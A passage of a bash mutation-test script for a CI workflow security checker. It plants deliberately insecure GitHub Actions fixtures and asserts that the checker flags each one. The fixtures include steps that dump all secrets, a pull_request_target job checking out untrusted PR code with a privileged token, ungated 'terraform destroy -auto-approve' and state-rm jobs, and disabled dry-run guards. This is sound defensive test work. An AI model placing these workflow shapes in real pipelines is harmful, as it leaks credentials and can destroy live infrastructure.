  g8_cause g1-5d-secrets-star-spaced-upper "$T/mut/g1-5d.tsv" "G1e:" "dynamic=['workflows/zz-g1e-star-spaced.yml']"
fi
MUTDIR="$(fixcopy g1-5e)"; assert_fixture_dir "$MUTDIR"
if mutate g1-5e-wrapped-tojson-secrets "$MUTDIR/tree/.github/workflows/tierb-mapping.yml" 1 '/^          DOPPLER_TOKEN:/a\          ALL: ${{ toJSON((secrets)) }}'; then
  fixcensus "$MUTDIR" "$T/mut/g1-5e.tsv" ""
  mutant_red g1-5e-wrapped-tojson-secrets wf_row "$T/mut/g1-5e.tsv" "G1e:"
  g8_cause g1-5e-wrapped-tojson-secrets "$T/mut/g1-5e.tsv" "G1e:" "dynamic=['workflows/tierb-mapping.yml']"
fi
MUTDIR="$(fixcopy g1-5f)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g1e-braces.yml" <<'EOF'
name: zz g1e braces in quoted string
on: workflow_dispatch
jobs:
  a:
    runs-on: ubuntu-24.04
    steps:
      - run: echo x
        env:
          ALL: ${{ format('a\', '}}', join(secrets.*, ' ')) }}
EOF
if fixture_written g1-5f-braces-in-quoted-string "$MUTDIR/tree/.github/workflows/zz-g1e-braces.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1-5f.tsv" ""
  mutant_red g1-5f-braces-in-quoted-string wf_row "$T/mut/g1-5f.tsv" "G1e:"
  g8_cause g1-5f-braces-in-quoted-string "$T/mut/g1-5f.tsv" "G1e:" "dynamic=['workflows/zz-g1e-braces.yml']"
fi
MUTDIR="$(fixcopy g1-5g)"; assert_fixture_dir "$MUTDIR"
if mutate g1-5g-unterminated-expr "$MUTDIR/tree/.github/workflows/tierb-mapping.yml" 1 '/^          DOPPLER_TOKEN:/a\          ALL: ${{ join(secrets.*, '"'"' '"'"')'; then
  fixcensus "$MUTDIR" "$T/mut/g1-5g.tsv" ""
  mutant_red g1-5g-unterminated-expr wf_row "$T/mut/g1-5g.tsv" "G1e:"
  g8_cause g1-5g-unterminated-expr "$T/mut/g1-5g.tsv" "G1e:" "dynamic=['workflows/tierb-mapping.yml']"
fi
MUTDIR="$(fixcopy g1-5h)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g1e-if.yml" <<'EOF'
name: zz g1e bare if
on: workflow_dispatch
jobs:
  a:
    runs-on: ubuntu-24.04
    steps:
      - IF: secrets.* != ''
        run: echo x
EOF
if fixture_written g1-5h-bare-if-secrets-star "$MUTDIR/tree/.github/workflows/zz-g1e-if.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1-5h.tsv" ""
  mutant_red g1-5h-bare-if-secrets-star wf_row "$T/mut/g1-5h.tsv" "G1e:"
  g8_cause g1-5h-bare-if-secrets-star "$T/mut/g1-5h.tsv" "G1e:" "dynamic=['workflows/zz-g1e-if.yml']"
fi
MUTDIR="$(fixcopy g1-5i)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g1e-key.yml" <<'EOF'
name: zz g1e yaml key
on: workflow_dispatch
jobs:
  a:
    runs-on: ubuntu-24.04
    steps:
      - run: echo x
        env:
          "${{ join(secrets.*, '_') }}": x
EOF
if fixture_written g1-5i-yaml-key-secrets-star "$MUTDIR/tree/.github/workflows/zz-g1e-key.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1-5i.tsv" ""
  mutant_red g1-5i-yaml-key-secrets-star wf_row "$T/mut/g1-5i.tsv" "G1e:"
  g8_cause g1-5i-yaml-key-secrets-star "$T/mut/g1-5i.tsv" "G1e:" "dynamic=['workflows/zz-g1e-key.yml']"
fi
mutant_red g1-5j-empty-scan wf_row "$T/empty-gh.tsv" "G1e:"
g8_cause g1-5j-empty-scan "$T/empty-gh.tsv" "G1e:" "0 files scanned"
MUTDIR="$(fixcopy g1-5k)"; assert_fixture_dir "$MUTDIR"
if mutate g1-5k-prose-secrets-star-must-pass "$MUTDIR/tree/.github/workflows/tierb-mapping.yml" 4 '/^          DOPPLER_TOKEN:/a\          OK_IN: ${{ inputs.secrets }}\n          OK_ID: ${{ secrets_ok }}
$a\          # unlike secrets.*\n          echo "secrets.* not exposed"'; then
  fixcensus "$MUTDIR" "$T/mut/g1-5k.tsv" ""
  if awk -F'\t' 'index($2, "G1e:") == 1 && $1 == "ok" { f = 1 } END { exit !f }' "$T/mut/g1-5k.tsv"; then
    pass "M-g1-5k-prose-secrets-star-must-pass: prose secrets.* and non-context inputs.secrets/secrets_ok stay GREEN on G1e"
  else
    fail "M-g1-5k-prose-secrets-star-must-pass: prose or non-context secrets identifier false-redded G1e" "$(awk -F'\t' 'index($2, "G1e:") == 1 { print }' "$T/mut/g1-5k.tsv" | cut -c1-200)"
  fi
fi
MUTDIR="$(fixcopy g1-5l)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g1e-bad.yml" <<'EOF'
name: zz g1e bad yaml
on: workflow_dispatch
jobs: [
EOF
if fixture_written g1-5l-unparseable-yaml "$MUTDIR/tree/.github/workflows/zz-g1e-bad.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1-5l.tsv" ""
  mutant_red g1-5l-unparseable-yaml wf_row "$T/mut/g1-5l.tsv" "G1e:"
  g8_cause g1-5l-unparseable-yaml "$T/mut/g1-5l.tsv" "G1e:" "unparsed=['workflows/zz-g1e-bad.yml']"
fi
MUTDIR="$(fixcopy g1-5m)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g1e-nl.yml" <<'EOF'
name: zz g1e newline dot
on: workflow_dispatch
jobs:
  a:
    runs-on: ubuntu-24.04
    steps:
      - run: echo x
        env:
          T: |
            ${{ secrets
            .
            DOPPLER_TOKEN_WRITE }}
EOF
if fixture_written g1-5m-multiline-newline-dot "$MUTDIR/tree/.github/workflows/zz-g1e-nl.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1-5m.tsv" ""
  mutant_red g1-5m-multiline-newline-dot wf_row "$T/mut/g1-5m.tsv" "G1e:"
  g8_cause g1-5m-multiline-newline-dot "$T/mut/g1-5m.tsv" "G1e:" "dynamic=['workflows/zz-g1e-nl.yml']"
fi
MUTDIR="$(fixcopy g1-5n)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz g1e tab dot\non: workflow_dispatch\njobs:\n  a:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo x\n        env:\n          T: "${{ secrets\t.\tDOPPLER_TOKEN_WRITE }}"\n' > "$MUTDIR/tree/.github/workflows/zz-g1e-tab.yml"
if fixture_written g1-5n-tab-dot "$MUTDIR/tree/.github/workflows/zz-g1e-tab.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1-5n.tsv" ""
  mutant_red g1-5n-tab-dot wf_row "$T/mut/g1-5n.tsv" "G1e:"
  g8_cause g1-5n-tab-dot "$T/mut/g1-5n.tsv" "G1e:" "dynamic=['workflows/zz-g1e-tab.yml']"
fi
MUTDIR="$(fixcopy g1-5o)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g1e-nondict.yml" <<'EOF'
- "${{ join(secrets.*, ' ') }}"
EOF
if fixture_written g1-5o-nondict-root "$MUTDIR/tree/.github/workflows/zz-g1e-nondict.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1-5o.tsv" ""
  mutant_red g1-5o-nondict-root wf_row "$T/mut/g1-5o.tsv" "G1e:"
  g8_cause g1-5o-nondict-root "$T/mut/g1-5o.tsv" "G1e:" "unparsed=['workflows/zz-g1e-nondict.yml']"
fi
# Row 7 — a `pull_request_target` job in a Tier-B environment that checks out the PR's own head.
MUTDIR="$(fixcopy g1-7)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non:\n  pull_request_target:\n    types: [opened]\njobs:\n  a:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n      - run: echo x\n        env:\n          T: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n' > "$MUTDIR/tree/.github/workflows/zz-prt.yml"
if fixture_written g1-7-pull-request-target "$MUTDIR/tree/.github/workflows/zz-prt.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1-7.tsv" ""
  mutant_red g1-7-pull-request-target wf_row "$T/mut/g1-7.tsv" "G1f:"
fi
# Row 8 (U5) — delete the `environment:` line from a Tier-B job that keeps its loader step. This is
# `git_data_host_replace` as it exists today: it shipped with no environment ON PURPOSE, so the row
# must red on that job plus a loader, not only on a synthetic one.
MUTDIR="$(fixcopy g1-8)"; assert_fixture_dir "$MUTDIR"
if mutate g1-8-environment-deleted "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml" 1 '/^    environment: web-platform-infra-apply$/d'; then
  fixcensus "$MUTDIR" "$T/mut/g1-8.tsv" ""
  mutant_red g1-8-environment-deleted wf_row "$T/mut/g1-8.tsv" "G1b:"
fi
# Rows 8b-8d (#12873) — the reusable-caller cover must not stretch. Each mutant makes the CALLER the
# only uncovered job: the called workflow stays free of G1b reds of its own.
# 8b: the called workflow has no Tier-B job, so no environment gates the secret it is handed.
MUTDIR="$(fixcopy g1-8b)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non:\n  workflow_call:\n    secrets:\n      DOPPLER_TOKEN_INFRA_PRIVILEGED:\n        required: false\njobs:\n  work:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo x\n' > "$MUTDIR/tree/.github/workflows/tierb-reusable-called.yml"
if fixture_written g1-8b-reusable-called-has-no-tierb-job "$MUTDIR/tree/.github/workflows/tierb-reusable-called.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1-8b.tsv" ""
  mutant_red g1-8b-reusable-called-has-no-tierb-job wf_row "$T/mut/g1-8b.tsv" "G1b:"
fi
# 8c: a REMOTE reusable workflow: its jobs are outside this census, so nothing proves an environment.
MUTDIR="$(fixcopy g1-8c)"; assert_fixture_dir "$MUTDIR"
if mutate g1-8c-reusable-caller-remote "$MUTDIR/tree/.github/workflows/tierb-reusable-caller.yml" 2 's|^    uses: \./\.github/workflows/tierb-reusable-called\.yml$|    uses: other-org/other-repo/.github/workflows/tierb-reusable-called.yml@0123456789abcdef0123456789abcdef01234567|'; then
  fixcensus "$MUTDIR" "$T/mut/g1-8c.tsv" ""
  mutant_red g1-8c-reusable-caller-remote wf_row "$T/mut/g1-8c.tsv" "G1b:"
fi
# 8d: the called file is not a `workflow_call` workflow, so it is not what the caller runs.
MUTDIR="$(fixcopy g1-8d)"; assert_fixture_dir "$MUTDIR"
if mutate g1-8d-reusable-called-not-workflow-call "$MUTDIR/tree/.github/workflows/tierb-reusable-called.yml" 2 's/^  workflow_call:$/  workflow_dispatch:/'; then
  fixcensus "$MUTDIR" "$T/mut/g1-8d.tsv" ""
  mutant_red g1-8d-reusable-called-not-workflow-call wf_row "$T/mut/g1-8d.tsv" "G1b:"
fi
# 8e (security review): a caller on `pull_request_target`. The called job runs with the caller's
# context (default-branch ref, so the main-only policy admits it) and G1f reads only its own
# `workflow_call` trigger, so a head checkout there would pass every row if this caller were covered.
MUTDIR="$(fixcopy g1-8e)"; assert_fixture_dir "$MUTDIR"
if mutate g1-8e-reusable-caller-on-pull-request-target "$MUTDIR/tree/.github/workflows/tierb-reusable-caller.yml" 2 's/^on: workflow_dispatch$/on: [pull_request_target]/'; then
  fixcensus "$MUTDIR" "$T/mut/g1-8e.tsv" ""
  mutant_red g1-8e-reusable-caller-on-pull-request-target wf_row "$T/mut/g1-8e.tsv" "G1b:"
fi
# 8f (security review): a "caller" that also carries its own `steps:` is not a pure call, so its body
# must not ride on the callee's environment.
MUTDIR="$(fixcopy g1-8f)"; assert_fixture_dir "$MUTDIR"
if mutate g1-8f-reusable-caller-with-steps "$MUTDIR/tree/.github/workflows/tierb-reusable-caller.yml" 2 '$a\    steps:\n      - run: echo x'; then
  fixcensus "$MUTDIR" "$T/mut/g1-8f.tsv" ""
  mutant_red g1-8f-reusable-caller-with-steps wf_row "$T/mut/g1-8f.tsv" "G1b:"
fi
# 8g (security review, round 2): one level of indirection. A pull_request_target workflow calls the
# caller, which is now `workflow_call` and forwards the secret; every job runs in the TOP context.
MUTDIR="$(fixcopy g1-8g)"; assert_fixture_dir "$MUTDIR"
if mutate g1-8g-reusable-caller-is-itself-workflow-call "$MUTDIR/tree/.github/workflows/tierb-reusable-caller.yml" 2 's/^on: workflow_dispatch$/on: workflow_call/'; then
  printf 'name: zz\non: pull_request_target\njobs:\n  top:\n    uses: ./.github/workflows/tierb-reusable-caller.yml\n' > "$MUTDIR/tree/.github/workflows/zz-top.yml"
  fixcensus "$MUTDIR" "$T/mut/g1-8g.tsv" ""
  mutant_red g1-8g-reusable-caller-is-itself-workflow-call wf_row "$T/mut/g1-8g.tsv" "G1b:"
fi
# 8h (security review, round 2): a `workflow_run` caller: default-branch context, and its head_sha
# can name a fork PR's code.
MUTDIR="$(fixcopy g1-8h)"; assert_fixture_dir "$MUTDIR"
if mutate g1-8h-reusable-caller-on-workflow-run "$MUTDIR/tree/.github/workflows/tierb-reusable-caller.yml" 2 's/^on: workflow_dispatch$/on: workflow_run/'; then
  fixcensus "$MUTDIR" "$T/mut/g1-8h.tsv" ""
  mutant_red g1-8h-reusable-caller-on-workflow-run wf_row "$T/mut/g1-8h.tsv" "G1b:"
fi
# 8i (security review, round 3): `issue_comment` runs on the default-branch ref and anyone can comment
# on a PR; no denylist named it, which is why the trigger check is an allowlist.
MUTDIR="$(fixcopy g1-8i)"; assert_fixture_dir "$MUTDIR"
if mutate g1-8i-reusable-caller-on-issue-comment "$MUTDIR/tree/.github/workflows/tierb-reusable-caller.yml" 2 's/^on: workflow_dispatch$/on: [workflow_dispatch, issue_comment]/'; then
  fixcensus "$MUTDIR" "$T/mut/g1-8i.tsv" ""
  mutant_red g1-8i-reusable-caller-on-issue-comment wf_row "$T/mut/g1-8i.tsv" "G1b:"
fi
# Row 9 (U5) — an environment OUTSIDE tier_b_environments: a name O3 never seeds, so GitHub
# auto-creates it with no branch policy at all.
MUTDIR="$(fixcopy g1-9)"; assert_fixture_dir "$MUTDIR"
if mutate g1-9-environment-outside-set "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 2 's/^    environment: infra-privileged$/    environment: web-platform-infra-apply-2/'; then
  fixcensus "$MUTDIR" "$T/mut/g1-9.tsv" ""
  mutant_red g1-9-environment-outside-set wf_row "$T/mut/g1-9.tsv" "G1c:"
fi
# Row 10 (review W1) — a DESTROY-ONLY job against the privileged-state root, no `environment:`,
# legacy loader only. This is git-data-rung2-rehearsal.yml::teardown as it shipped: it names no
# environment secret and runs no `terraform apply`, so the classifier scored it Tier A and G1h —
# "every state writer is Tier B" — never saw it. A destroy writes the same state object.
MUTDIR="$(fixcopy g1-10)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\nenv:\n  INFRA_DIR: apps/web-platform/infra\njobs:\n  teardown:\n    runs-on: ubuntu-24.04\n    steps:\n      - uses: ./.github/actions/infra-credentials\n        with:\n          doppler-token-legacy: ${{ secrets.DOPPLER_TOKEN }}\n      - name: Teardown\n        working-directory: ${{ env.INFRA_DIR }}\n        env:\n          DOPPLER_TOKEN: ${{ secrets.DOPPLER_TOKEN }}\n        run: |\n          set -euo pipefail\n          doppler run --preserve-env -p soleur -c prd_terraform --name-transformer tf-var -- \\\n            terraform destroy -auto-approve -input=false\n' > "$MUTDIR/tree/.github/workflows/zz-destroy.yml"
if fixture_written g1-10-destroy-only-no-environment "$MUTDIR/tree/.github/workflows/zz-destroy.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1-10.tsv" ""
  mutant_red g1-10-destroy-only-no-environment wf_row "$T/mut/g1-10.tsv" "G1h:"
fi

# Row 11 (#6604 step 7) — a STATE-RM-ONLY job against the privileged-state root, no `environment:`.
# `terraform state rm` writes the same state object an apply does; before the STATE_WRITE widening this
# job scored Tier A and G1h never saw it (workspaces-plaintext-forget.yml was the instance, retired in #6604 PR B).
MUTDIR="$(fixcopy g1-11)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\nenv:\n  INFRA_DIR: apps/web-platform/infra\njobs:\n  forget:\n    runs-on: ubuntu-24.04\n    steps:\n      - uses: ./.github/actions/infra-credentials\n        with:\n          doppler-token-legacy: ${{ secrets.DOPPLER_TOKEN }}\n      - name: Forget\n        working-directory: ${{ env.INFRA_DIR }}\n        run: |\n          set -euo pipefail\n          terraform state rm \x27hcloud_volume.workspaces["web-1"]\x27\n' > "$MUTDIR/tree/.github/workflows/zz-forget.yml"
if fixture_written g1-11-state-rm-only-no-environment "$MUTDIR/tree/.github/workflows/zz-forget.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1-11.tsv" ""
  mutant_red g1-11-state-rm-only-no-environment wf_row "$T/mut/g1-11.tsv" "G1h:"
fi

# ── G1g: the read-only-first allowance must not be launderable by a comment ──────────
# (The allowance itself was removed in #9927 item 8b; this mutant stays as the proof that a comment naming the safe form still
# legalises nothing.) It was 1-of-1 on the live tree (`workspaces-luks-cutover::cutover`), so anything
# that satisfies it cheaply removes the row's only teeth. `_first` is a raw scan, so a single
# comment NAMING the read-only read above a bare privileged read used to make that read legal
# -- and "mention the safe form in a comment" is what a reader does when a lint complains.
MUTDIR="$(fixcopy g1-g1)"; assert_fixture_dir "$MUTDIR"
if mutate g1-g1-comment-laundered "$MUTDIR/tree/.github/workflows/tiera.yml" 2 \
     '$a\          # the read-only path is `doppler secrets get HCLOUD_TOKEN_READONLY --plain`\n          HCLOUD_TOKEN=$(doppler secrets get HCLOUD_TOKEN -p soleur -c prd_terraform --plain)'; then
  fixcensus "$MUTDIR" "$T/mut/g1-g1.tsv" ""
  mutant_red g1-g1-comment-laundered wf_row "$T/mut/g1-g1.tsv" "G1g:"
fi
# (#9927 item 8b) The allowance is DELETED, so what used to be this row's POSITIVE control is now
# its NEGATIVE one: a genuine read-only-first read followed by a bare read/write fallback is RED.
# Keeping the fixture byte-identical to the old positive control is the point -- it proves the
# row went RED because the allowance is gone, not because the fixture changed.
MUTDIR="$(fixcopy g1-g2)"; assert_fixture_dir "$MUTDIR"
if mutate g1-g2-ro-first-fallback-now-red "$MUTDIR/tree/.github/workflows/tiera.yml" 2 \
     '$a\          RO=$(doppler secrets get HCLOUD_TOKEN_READONLY -p soleur -c prd_terraform --plain)\n          HCLOUD_TOKEN=${RO:-$(doppler secrets get HCLOUD_TOKEN -p soleur -c prd_terraform --plain)}'; then
  fixcensus "$MUTDIR" "$T/mut/g1-g2.tsv" ""
  mutant_red g1-g2-ro-first-fallback-now-red wf_row "$T/mut/g1-g2.tsv" "G1g:"
fi

# (#9927 item 8b) SITE B shape: the config is named by a step `env:` (`DOPPLER_CONFIG: prd_terraform`),
# not by `-c`, which is how the infra-validation PR-plan step reads its Hetzner value. The
# command-line-only detection never saw it, so the fallback sat there unscanned.
MUTDIR="$(fixcopy g1-g3)"; assert_fixture_dir "$MUTDIR"
if mutate g1-g3-env-config-read "$MUTDIR/tree/.github/workflows/tiera.yml" 5 \
     '$a\      - name: Read\n        env:\n          DOPPLER_CONFIG: prd_terraform\n        run: |\n          HCLOUD_TOKEN=$(doppler secrets get HCLOUD_TOKEN --plain)'; then
  fixcensus "$MUTDIR" "$T/mut/g1-g3.tsv" ""
  mutant_red g1-g3-env-config-read wf_row "$T/mut/g1-g3.tsv" "G1g:"
fi

# (#9927 item 8b) G1j: drop the `environment:` key from ONE loader job. The loader's legacy arm
# exports only the read-only Hetzner token (or nothing), and no read/write token exists in Tier A, so a loader job with no Tier-B
# environment loses the privileged token silently. (G1j proves the environment is DECLARED; whether a job takes the Tier-B arm depends on the secret.)
MUTDIR="$(fixcopy g1-j1)"; assert_fixture_dir "$MUTDIR"
if mutate g1-j1-loader-job-without-environment "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 \
     '0,/^    environment: infra-privileged$/{/^    environment: infra-privileged$/d}'; then
  fixcensus "$MUTDIR" "$T/mut/g1-j1.tsv" ""
  mutant_red g1-j1-loader-job-without-environment wf_row "$T/mut/g1-j1.tsv" "G1j:"
fi
# ...and the FLOOR: a tree whose workflows call the loader zero times is a RED, not a vacuous
# green (the population is what the row quantifies over).
MUTDIR="$(fixcopy g1-j2)"; assert_fixture_dir "$MUTDIR"
_j2n=0
for _f in "$MUTDIR"/tree/.github/workflows/*.yml; do
  _before="$(grep -cE '^[[:space:]]*-?[[:space:]]*uses:[[:space:]]*\./\.github/actions/infra-credentials[[:space:]]*$' "$_f" || true)"
  [ "${_before:-0}" -gt 0 ] || continue
  sed -E -i 's#^([[:space:]]*-?[[:space:]]*uses:[[:space:]]*)\./\.github/actions/infra-credentials[[:space:]]*$#\1./.github/actions/zz-not-the-loader#' "$_f"
  _j2n=$((_j2n + _before))
done
if [ "$_j2n" -gt 0 ]; then
  MUTANTS_RUN=$((MUTANTS_RUN + 1)); pass "M-g1-j2-zero-loader-jobs: removed $_j2n loader call(s) from a pristine copy"
  fixcensus "$MUTDIR" "$T/mut/g1-j2.tsv" ""
  mutant_red g1-j2-zero-loader-jobs wf_row "$T/mut/g1-j2.tsv" "G1j:"
else
  fail "M-g1-j2-zero-loader-jobs: found no loader call in the fixture workflows to remove"
fi

# ── Guard 5 ─────────────────────────────────────────────────────────────────────────
# Row 5a — drop the guard from ONE apply step. This is the edit nothing caught: seven of
# these keys shipped pinned by no test, and an O4b rehearsal that silently applies destroys a
# live host while the operator believes they are dry-running.
MUTDIR="$(fixcopy g5-a)"; assert_fixture_dir "$MUTDIR"
if mutate g5-a-guard-dropped "$MUTDIR/tree/.github/workflows/replace.yml" 1 \
     '0,/^        if: inputs.plan_only != true$/{/^        if: inputs.plan_only != true$/d}'; then
  fixcensus "$MUTDIR" "$T/mut/g5-a.tsv" ""
  mutant_red g5-a-guard-dropped wf_row "$T/mut/g5-a.tsv" "G5a:"
fi
# Row 5b — INVERT one guard so the step is ENABLED by plan_only. The rehearsal then does the
# one thing it exists not to do, and G5a alone stays green because the guard is still there.
MUTDIR="$(fixcopy g5-b)"; assert_fixture_dir "$MUTDIR"
if mutate g5-b-guard-inverted "$MUTDIR/tree/.github/workflows/replace.yml" 4 \
     's/^        if: inputs.plan_only != true$/        if: inputs.plan_only == true/'; then
  fixcensus "$MUTDIR" "$T/mut/g5-b.tsv" ""
  mutant_red g5-b-guard-inverted wf_row "$T/mut/g5-b.tsv" "G5b:"
fi
# Row 5c — give an INTERLOCK an `if:`. A gate an operator can arrange to skip is the opposite
# of a gate, and this is the shape a "make the rehearsal quieter" edit naturally takes.
MUTDIR="$(fixcopy g5-c)"; assert_fixture_dir "$MUTDIR"
if mutate g5-c-gate-conditional "$MUTDIR/tree/.github/workflows/replace.yml" 1 \
     '/^      - name: Authorization-map interlock$/a\        if: inputs.plan_only != true'; then
  fixcensus "$MUTDIR" "$T/mut/g5-c.tsv" ""
  mutant_red g5-c-gate-conditional wf_row "$T/mut/g5-c.tsv" "G5c:"
fi

# ── G1i-pre: the alias LICENCE, in both directions ───────────────────────────────────
# Row i1 — replace the two real alias exports with a COMMENT naming both tokens. A raw
# substring test over action.yml's text reads True here, licenses the
# `${AWS_ACCESS_KEY_ID:-...}` exemption at every extract step, and the loader exports
# nothing. This is the mutant that measured GREEN before the command-position fix.
MUTDIR="$(fixcopy g1-i1)"; assert_fixture_dir "$MUTDIR"
if mutate g1-i1-alias-commented "$MUTDIR/tree/.github/actions/infra-credentials/action.yml" 4 \
     's/^(\s*)printf .AWS_(ACCESS_KEY_ID|SECRET_ACCESS_KEY)<<.*$/\1# AWS_\2<< via TF_STATE_AWS_ACCESS_KEY_ID/'; then
  fixcensus "$MUTDIR" "$T/mut/g1-i1.tsv" ""
  mutant_red g1-i1-alias-commented wf_row "$T/mut/g1-i1.tsv" "G1i-pre:"
fi
# Row i2 — keep both exports, but source them from somewhere that is NOT the Tier-B pair.
# The first clause alone is satisfied; this is the R7 defect with the appearance of the fix.
MUTDIR="$(fixcopy g1-i2)"; assert_fixture_dir "$MUTDIR"
if mutate g1-i2-alias-wrong-source "$MUTDIR/tree/.github/actions/infra-credentials/action.yml" 4 \
     's/TF_STATE_AWS_(ACCESS_KEY_ID|SECRET_ACCESS_KEY)/LEGACY_AWS_\1/'; then
  fixcensus "$MUTDIR" "$T/mut/g1-i2.tsv" ""
  mutant_red g1-i2-alias-wrong-source wf_row "$T/mut/g1-i2.tsv" "G1i-pre:"
fi
# Row i3 — the measured O8 regression shape: the root-key root's extract step prefers the
# GENERIC AWS_* alias (the legacy-bucket pair) over GIT_DATA_ROOT_STATE_AWS_*. G1i alone stays
# green on this — it counts the alias form as compliant; only the root-specificity row sees it.
MUTDIR="$(fixcopy g1-i3)"; assert_fixture_dir "$MUTDIR"
if mutate g1-i3-rootkey-pair-dropped "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml" 4 \
     's/\$\{GIT_DATA_ROOT_STATE_AWS_(ACCESS_KEY_ID|SECRET_ACCESS_KEY):-//g'; then
  fixcensus "$MUTDIR" "$T/mut/g1-i3.tsv" ""
  mutant_red g1-i3-rootkey-pair-dropped wf_row "$T/mut/g1-i3.tsv" "G1i-rk:"
fi
# Row i4 — the REORDER shape review named: the GIT_DATA pair still appears (satisfying presence
# and the doppler-order limb) but the generic alias wins precedence — the exact O8 defect.
MUTDIR="$(fixcopy g1-i4)"; assert_fixture_dir "$MUTDIR"
if mutate g1-i4-rootkey-pair-reordered "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml" 4 \
     's/\$\{GIT_DATA_ROOT_STATE_AWS_(\w+):-\$\{AWS_\1/\$\{AWS_\1:-\$\{GIT_DATA_ROOT_STATE_AWS_\1/g'; then
  fixcensus "$MUTDIR" "$T/mut/g1-i4.tsv" ""
  mutant_red g1-i4-rootkey-pair-reordered wf_row "$T/mut/g1-i4.tsv" "G1i-rk:"
fi

# ── AC7b limb 3 / G1k (#10990): local .sh state-writers ────────────────────────────────
# Each row also asserts its CAUSE on the detail line where the contract names one (the
# g4e_cause convention): a later fixture edit that reds the row for a different reason would
# otherwise keep it "RED" while testing nothing it names.
g1k_cause() { # <name> <tsv> <detail substring>
  local d; d="$(awk -F'\t' 'index($2, "G1k:") == 1 { print $3 }' "$2")"
  case "$d" in
    *"$3"*) pass "M-$1: G1k reds for its named cause ($3)" ;;
    *) fail "M-$1: G1k's detail does not carry its named cause" "want [$3] got [${d:0:200}]" ;;
  esac
}
# Row k1 — a `.sh` state-writer sourcing the ambient backend pair from prd_terraform: the exact
# buggy shape the runbook's §Local Terraform invocation warns against (the read-only pair 403s
# the apply's state PutObject mid-run). The row must name the file.
MUTDIR="$(fixcopy g1-k1)"; assert_fixture_dir "$MUTDIR"
printf '#!/usr/bin/env bash\nset -euo pipefail\nexport AWS_ACCESS_KEY_ID="$(doppler secrets get AWS_ACCESS_KEY_ID -p soleur -c prd_terraform --plain)"\nexport AWS_SECRET_ACCESS_KEY="$(doppler secrets get AWS_SECRET_ACCESS_KEY -p soleur -c prd_terraform --plain)"\nterraform apply -input=false -auto-approve\n' > "$MUTDIR/tree/scripts/zz-prd-writer.sh"
if fixture_written g1-k1-prd-terraform-pair "$MUTDIR/tree/scripts/zz-prd-writer.sh"; then
  fixcensus "$MUTDIR" "$T/mut/g1-k1.tsv" ""
  mutant_red g1-k1-prd-terraform-pair wf_row "$T/mut/g1-k1.tsv" "G1k:"
  g1k_cause g1-k1-prd-terraform-pair "$T/mut/g1-k1.tsv" "scripts/zz-prd-writer.sh"
fi
# Row k2 — DISPATCH/ANTI-VACUITY: the guard's write-token set dropped (a fixture `apply` now reads
# as read-only), so no `.sh` classifies as a state-writer and the population floor goes unmet.
MUTDIR="$(fixcopy g1-k2)"; assert_fixture_dir "$MUTDIR"
cp "$T/ipt.py" "$T/ipt-g1-k2.py" || { printf 'FAIL SETUP: g1-k2 checker copy\n' >&2; exit 1; }
if mutate g1-k2-write-token-set-dropped "$T/ipt-g1-k2.py" 2 's/^SH_WRITE_VERBS = .*/SH_WRITE_VERBS = set()/'; then
  python3 "$T/ipt-g1-k2.py" "$MUTDIR/tree/.github" "$MUTDIR/tree" "" "$MUTDIR/base" > "$T/mut/g1-k2.tsv" 2> "$T/mut/g1-k2.tsv.err"
  mutant_red g1-k2-write-token-set-dropped wf_row "$T/mut/g1-k2.tsv" "G1k:"
fi
# Row k3 — SECOND MEMBER: the compliant scripts stay; a SECOND `.sh` state-writer carries the
# prd_terraform pair. A census that stops at the first member stays green here.
MUTDIR="$(fixcopy g1-k3)"; assert_fixture_dir "$MUTDIR"
printf '#!/usr/bin/env bash\nset -euo pipefail\nAWS_ACCESS_KEY_ID=$(doppler secrets get AWS_ACCESS_KEY_ID -p soleur -c prd_terraform --plain)\nAWS_SECRET_ACCESS_KEY=$(doppler secrets get AWS_SECRET_ACCESS_KEY -p soleur -c prd_terraform --plain)\nexport AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY\nterraform import hcloud_server.web 12345\n' > "$MUTDIR/tree/apps/cla-evidence/infra/zz-second.sh"
if fixture_written g1-k3-second-member-prd-pair "$MUTDIR/tree/apps/cla-evidence/infra/zz-second.sh"; then
  fixcensus "$MUTDIR" "$T/mut/g1-k3.tsv" ""
  mutant_red g1-k3-second-member-prd-pair wf_row "$T/mut/g1-k3.tsv" "G1k:"
  g1k_cause g1-k3-second-member-prd-pair "$T/mut/g1-k3.tsv" "apps/cla-evidence/infra/zz-second.sh"
fi
# Row k4 — HALF-SET: the compliant writer keeps only its ACCESS_KEY_ID leg (the secret leg
